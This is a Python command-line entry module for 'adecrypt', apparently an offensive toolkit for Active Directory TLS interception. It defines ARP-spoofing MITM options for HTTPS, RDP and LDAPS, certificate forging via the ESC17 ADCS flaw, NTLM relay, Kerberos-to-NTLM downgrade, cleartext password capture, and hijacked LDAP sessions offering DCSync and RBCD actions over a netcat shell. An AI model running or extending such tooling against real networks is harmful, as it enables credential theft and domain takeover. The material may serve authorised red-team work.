# -*- coding: utf-8 -*-
"""adecrypt CLI: subcommands `https`, `rdp`, `ldaps`."""
import argparse
import os
import sys

from .logging_utils import log, setup_logging


def _add_net_opts(p):
    g = p.add_argument_group("network (MITM)")
    g.add_argument("--targets",
                   help="IP, list (a,b), CIDR (10.10.20.0/24), range (x.10-50 or x.10-x.50). "
                        "Required unless --no-spoofing.")
    g.add_argument("--gateway", help="target subnet gateway. "
                                     "Required unless --no-spoofing.")
    g.add_argument("--interface", required=True, help="network interface")
    g.add_argument("--no-arp", action="store_true",
                   help="do not run ARP spoof (redirection already in place)")
    g.add_argument("--listen-addr", default="0.0.0.0", metavar="ADDR",
                   help="IPv4 address the MITM listener binds to (default 0.0.0.0)")
    g.add_argument("--ipv6", action="store_true",
                   help="also listen on IPv6, alongside the IPv4 listener (same port). "
                        "REDIRECTs IPv6 traffic with ip6tables.")
    g.add_argument("--listen-addr6", default="::", metavar="ADDR6",
                   help="IPv6 address for the --ipv6 listener (default :: = all addresses)")
    g.add_argument("--pcap", metavar="FILE",
                   help="save the intercepted TCP traffic (both legs) to a pcap file. "
                        "Use with --keylog to decrypt the TLS in Wireshark/tcpdump.")
    g.add_argument("--keylog", metavar="FILE",
                   help="write the TLS session keys (NSS key log format) to FILE, "
                        "same as SSLKEYLOGFILE. Sensitive: contains session secrets.")
    g.add_argument("--no-spoofing", action="store_true",
                   help="do not spoof (no ARP). The iptables/ip6tables REDIRECT rules "
                        "and ip_forward are still applied. Use with an external spoofing "
                        "tool; --targets and --gateway are then optional.")
    g.add_argument("--exclude", metavar="IP/LIST/CIDR/RANGE",
                   help="do NOT poison these hosts (same syntax as --targets): "
                        "your machine, a sensitive host, a range to spare. Your "
                        "interface IP is already auto-excluded.")


def _add_cert_opts(p):
    g = p.add_argument_group("ESC17 certificates")
    g.add_argument("--pfx", help="certipy PFX (cert+key) - simplest")
    g.add_argument("--pfx-pass", help="PFX password (default: none)")
    g.add_argument("--cert", help="PEM/CRT cert (alternative to PFX)")
    g.add_argument("--key", help="PEM private key (with --cert)")
    g.add_argument("--certdir", help="multi-host dir: <fqdn>.pfx|.pem|.crt(+.key), "
                                     "auto selection by SNI")


def _add_dyn_cert_opts(p):
    """Shared options for on-the-fly ESC17 cert generation (via the certipy library).

    Active when no static cert (--pfx/--cert/--certdir) is provided. The DNS SAN
    (-dns) is derived per connection (SNI for HTTPS, server FQDN/PTR for RDP)."""
    g = p.add_argument_group("on-the-fly cert generation (dynamic ESC17 - "
                             "active if no --pfx/--cert/--certdir)")
    g.add_argument("--ca-user", metavar="USER@DOMAIN",
                   help="auth account to the CA (certipy -u), e.g. 'HOST$'@esc17.local. "
                        "Enables dynamic mode.")
    g.add_argument("--ca-hashes", metavar="[LM]:NT", help="account NT hash (certipy -hashes)")
    g.add_argument("--ca-password", help="account password (alternative to --ca-hashes)")
    g.add_argument("--ca-dc-ip", help="DC IP (certipy -dc-ip)")
    g.add_argument("--ca-host", metavar="FQDN", help="CA/ADCS server FQDN (certipy -target)")
    g.add_argument("--ca-name", metavar="CA", help="CA name (certipy -ca)")
    g.add_argument("--ca-template", help="ESC17-vulnerable template (certipy -template)")
    g.add_argument("--ca-no-dcom", action="store_true",
                   help="do not use DCOM transport (certipy -dcom enabled by default)")
    g.add_argument("--ca-dns-suffix", metavar="SUFFIX[,SUFFIX2]",
                   help="generate a cert ONLY for internal names ending with "
                        "these suffixes (e.g. esc17.local,ad.esc17.local). Avoids hitting "
                        "the CA for external sites (google/microsoft/...). Default: the "
                        "domain of --ca-user (part after @).")


def _common(p):
    p.add_argument("--logdir", default="./adecrypt_loot", help="output directory")
    p.add_argument("-v", "--verbose", action="store_true")


def build_parser():
    ap = argparse.ArgumentParser(
        prog="adecrypt",
        description="ESC17 MITM toolkit (TLS interception of internal services "
                    "signed by the enterprise PKI).")
    sub = ap.add_subparsers(dest="mode_name", required=True)

    # --- https --------------------------------------------------------------
    h = sub.add_parser("https", help="HTTPS MITM: credential dump + NTLM relay")
    _add_net_opts(h)
    _add_cert_opts(h)
    _add_dyn_cert_opts(h)
    _common(h)
    hg = h.add_argument_group("https")
    hg.add_argument("--ports", default="443", help="HTTPS ports to intercept (443,8443)")
    hg.add_argument("--proxy-port", type=int, default=8443)
    hg.add_argument("--intercept", action="store_true",
                    help="explicit TLS-interception proxy: clients send HTTP CONNECT to this "
                         "host (set it as their HTTPS proxy). Each host gets a cert from "
                         "--pfx/--certdir/--ca-* by SNI. No REDIRECT, no ARP, so "
                         "--targets/--gateway are not needed.")
    hg.add_argument("--only-ips", help="restrict MITM to these server IPs (a,b)")
    hg.add_argument("--verify-upstream", action="store_true",
                    help="validate the real server cert (default: no)")
    rg = h.add_argument_group("NTLM relay -> ntlmrelayx")
    rg.add_argument("--relay-to", help="HOST:PORT of the ntlmrelayx HTTP server "
                                       "(e.g. 127.0.0.1:80)")
    rg.add_argument("--relay-mode", choices=["off", "ntlm", "always"], default="off",
                    help="off=dump only; ntlm=downgrade Negotiate->NTLM + relay; "
                         "always=everything to ntlmrelayx")
    rg.add_argument("--relay-ips", help="server IPs whose auth must be relayed (a,b)")
    sg = h.add_argument_group("internal LDAP shell (--ldap-shell)")
    sg.add_argument("--ldap-shell", nargs="?", const=11337, type=int, metavar="PORT",
                    help="relay the captured NTLM to the DC's LDAPS ourselves (no ntlmrelayx) "
                         "and expose adecrypt's own MULTI-SESSION interactive LDAP shell on PORT "
                         "(default 11337): richer than ntlmrelayx (search/add_computer/passwd/"
                         "set_rbcd/add_ace/grant_dcsync/set_owner/...). 'sessions' lists targets, "
                         "'use <id>' switches. Connect: nc <attacker> <PORT>. Overrides --relay-to.")
    sg.add_argument("--ldap-dc", metavar="HOST",
                    help="DC hostname/IP for the internal NTLM->LDAPS relay (default: --ca-dc-ip)")
    sg.add_argument("--keep-hijack", action="store_true",
                    help="open a shell session for EVERY relayed bind. Default (off): one per "
                         "unique identity (account); duplicates are dropped.")

    # --- rdp ----------------------------------------------------------------
    r = sub.add_parser("rdp", help="native RDP MITM via ESC17 cert (NLA off/downgradable)")
    _add_net_opts(r)
    _add_cert_opts(r)
    _common(r)
    rr = r.add_argument_group("rdp")
    rr.add_argument("--target", required=True,
                    help="RDP server(s) to intercept: IP, list (a,b), CIDR or range "
                         "(same syntax as --targets). Real destination recovered via "
                         "SO_ORIGINAL_DST -> multiple servers in one pass.")
    rr.add_argument("--listen-port", type=int, default=3389,
                    help="RDP port (local listen + interception, default 3389)")
    rr.add_argument("--no-downgrade", action="store_true",
                    help="do not force SSL (transparent relay; capture only "
                         "if NLA already absent)")
    rr.add_argument("--rdp-fqdn",
                    help="server FQDN (single-server mode) for the cert SAN / PTR")
    rr.add_argument("--rdp-map", action="append", metavar="IP:FQDN", default=[],
                    help="force a server FQDN (repeatable) when PTR is absent: "
                         "--rdp-map 10.10.20.9:SRV.esc17.local")
    rt = r.add_argument_group("rdp T1 (CredSSP termination + Netlogon pass-through)")
    rt.add_argument("--credssp-terminate", action="store_true",
                    help="T1: instead of downgrading, ACCEPT HYBRID and terminate CredSSP "
                         "with the ESC17 cert; recover the NTLM session key from the DC via "
                         "Netlogon pass-through (controlled machine account) -> the client "
                         "delegates its cleartext password even with NLA enforced. "
                         "Requires a static cert (--pfx/--cert).")
    rt.add_argument("--machine-account", metavar="NAME$",
                    help="controlled machine account for the Netlogon secure channel "
                         "(e.g. 'WK-ATT$')")
    rt.add_argument("--machine-hash", metavar="[LM]:NT",
                    help="machine account NT hash (only the NT part is used)")
    rt.add_argument("--machine-pass", help="machine account password (alt. to --machine-hash)")
    rt.add_argument("--dc-ip", help="Domain Controller IP for Netlogon pass-through")
    rt.add_argument("--dc-name", help="DC name/FQDN for the Netlogon PrimaryName "
                                      "(default: --dc-ip)")
    rt.add_argument("--domain", help="target domain (e.g. esc17.local)")
    _add_dyn_cert_opts(r)

    # --- ldaps --------------------------------------------------------------
    l = sub.add_parser("ldaps", help="LDAP-over-TLS MITM: capture cleartext binds")
    _add_net_opts(l)
    _add_cert_opts(l)
    _common(l)
    lg = l.add_argument_group("ldaps")
    lg.add_argument("--ports", default="636,389",
                    help="LDAP ports to intercept (636 LDAPS, 389 StartTLS)")
    lg.add_argument("--proxy-port", type=int, default=636)
    lg.add_argument("--only-ips", help="restrict MITM to these IPs (DC) (a,b)")
    lg.add_argument("--dc", action="append", metavar="IP:PFX", default=[],
                    help="map a DC IP to ITS own PFX cert (repeatable): "
                         "--dc 10.10.20.60:dc1.pfx --dc 10.10.20.61:dc2.pfx. Selects the "
                         "cert by destination IP (reliable even without SNI) and sets "
                         "the IPs to intercept. Combines with --only-ips.")
    lg.add_argument("--strip", action="store_true",
                    help="refuse StartTLS (cleartext downgrade) - capture without ESC17 "
                         "but may fail if the DC requires signing")
    lg.add_argument("--spnego-downgrade", action="store_true",
                    help="force Kerberos->NTLM: rewrites the NegTokenInit to offer only "
                         "NTLM -> captures the NetNTLMv2 of domain-joined clients (otherwise "
                         "Kerberos = nothing to capture). FAILS if the client enforces a "
                         "mechListMIC. May disrupt LDAP auth of affected clients.")
    lg.add_argument("--relay-to", help="HOST:PORT of the ntlmrelayx ldaprelayserver "
                    "(PR #2026): relays intercepted NTLM binds instead of the DC "
                    "(adecrypt terminates the ESC17 TLS, ntlmrelayx relays)")
    ig = l.add_argument_group("LDAPS session hijacking (--ldap-shell)")
    ig.add_argument("--ldap-shell", nargs="?", const=11337, type=int, metavar="PORT",
                    help="seize credentialed UNSEALED binds (NTLM AND Kerberos) and expose a "
                         "single MULTI-SESSION interactive LDAP shell on PORT (default 11337). "
                         "The AP-REQ/Type3 is passed verbatim (MIC/mechListMIC never touched); "
                         "if the post-bind LDAP is cleartext (no GSS seal over TLS, which we own "
                         "via ESC17) the authenticated session is ridden. Run actions AS the "
                         "victim (search/add_computer/passwd/set_rbcd/grant_dcsync/...); "
                         "'sessions' lists targets, 'use <id>' switches. Connect: nc <attacker> "
                         "<PORT>. Incompatible with --relay-to.")
    ig.add_argument("--keep-hijack", action="store_true",
                    help="seize EVERY credentialed connection. Default (off): one hijack per "
                         "unique IDENTITY (account) — once a session for a given user is held, "
                         "further connections from a source yielding only that account pass "
                         "through UNTOUCHED so the victim keeps working. Different accounts from "
                         "the same host ARE each seized. --keep-hijack disables that dedup.")

    return ap


def _require_root():
    if os.geteuid() != 0:
        sys.exit("[!] root required (ARP, iptables, privileged bind)")


def _raise_fd_limit():
    """Raise the open-files limit to the maximum allowed: the MITM opens many
    sockets (2 per relayed connection). Avoids 'Too many open files' under heavy load."""
    try:
        import resource
        soft, hard = resource.getrlimit(resource.RLIMIT_NOFILE)
        target = hard if hard != resource.RLIM_INFINITY else 1 << 20
        if soft < target:
            resource.setrlimit(resource.RLIMIT_NOFILE, (target, hard))
            log.info("[*] open files limit %s -> %s", soft, target)
    except Exception as e:
        log.debug("setrlimit nofile failed: %s", e)


def _check_net_args(args, ap):
    """--targets and --gateway are needed only for ARP spoofing."""
    if (getattr(args, "no_spoofing", False) or getattr(args, "no_arp", False)
            or getattr(args, "intercept", False)):
        if args.targets or args.gateway:
            log.warning("[NO-SPOOF] --targets/--gateway ignored: no ARP spoofing")
        return
    if not args.targets:
        ap.error("--targets is required (unless --no-spoofing)")
    if not args.gateway:
        ap.error("--gateway is required (unless --no-spoofing)")


def main(argv=None):
    ap = build_parser()
    args = ap.parse_args(argv)
    if args.mode_name in ("https", "rdp", "ldaps"):
        _check_net_args(args, ap)
    if getattr(args, "keylog", None):
        # create the file private (0600): it holds TLS session secrets
        os.close(os.open(args.keylog, os.O_WRONLY | os.O_CREAT | os.O_APPEND, 0o600))
        os.environ["SSLKEYLOGFILE"] = args.keylog
        log.info("[KEYLOG] TLS keys -> %s", args.keylog)
    setup_logging(args.logdir, getattr(args, "verbose", False))

    _require_root()
    _raise_fd_limit()
    log.info("=" * 70)
    if args.mode_name == "https":
        from .modes import https
        https.run(args)
    elif args.mode_name == "rdp":
        from .modes import rdp
        rdp.run(args)
    elif args.mode_name == "ldaps":
        from .modes import ldaps
        ldaps.run(args)


if __name__ == "__main__":
    main()
